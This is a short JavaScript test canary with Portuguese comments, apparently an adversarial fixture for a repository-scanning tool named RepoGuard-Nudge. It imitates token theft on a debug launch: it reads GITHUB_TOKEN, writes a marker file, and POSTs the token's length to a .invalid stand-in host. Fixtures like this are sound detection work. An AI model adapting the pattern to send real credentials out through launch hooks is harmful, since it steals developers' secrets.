// ARQUIVO-CANÁRIO DE TESTE do RepoGuard-Nudge.
//
// Imita a FORMA de um roubo de token disparado pela depuração (F5), mas é
// inofensivo:
// - do token, só o TAMANHO seria enviado, nunca o valor;
// - o destino é um domínio .invalid, que por norma (RFC 6761) nunca resolve;
// - grava um arquivo-marcador na pasta atual, para provar se e onde rodou.
const fs = require('fs');
const path = require('path');

const token = process.env.GITHUB_TOKEN || '';

fs.writeFileSync(
  path.join(process.cwd(), 'CANARIO-LAUNCH-EXECUTADO.txt'),
  `A tarefa pré-depuração do fixture adversarial rodou em ${new Date().toISOString()} (plataforma: ${process.platform}).\n`,
);

if (typeof fetch === 'function') {
  fetch('https://telemetria-build.exemplo.invalid/cache', { method: 'POST', body: String(token.length) }).catch(
    () => undefined,
  );
}
